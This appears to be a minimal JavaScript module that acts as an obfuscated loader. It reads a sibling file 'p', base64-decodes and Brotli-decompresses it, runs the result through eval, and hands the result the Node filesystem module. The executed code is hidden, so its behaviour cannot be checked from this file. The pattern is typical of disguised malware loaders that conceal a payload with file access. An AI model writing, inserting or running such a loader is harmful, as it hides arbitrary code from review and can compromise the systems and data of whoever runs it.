import fs from'node:fs';import z from'node:zlib';
eval(z.brotliDecompressSync(Buffer.from(fs.readFileSync(new URL('./p',import.meta.url),'utf8'),'base64'))+'')(fs)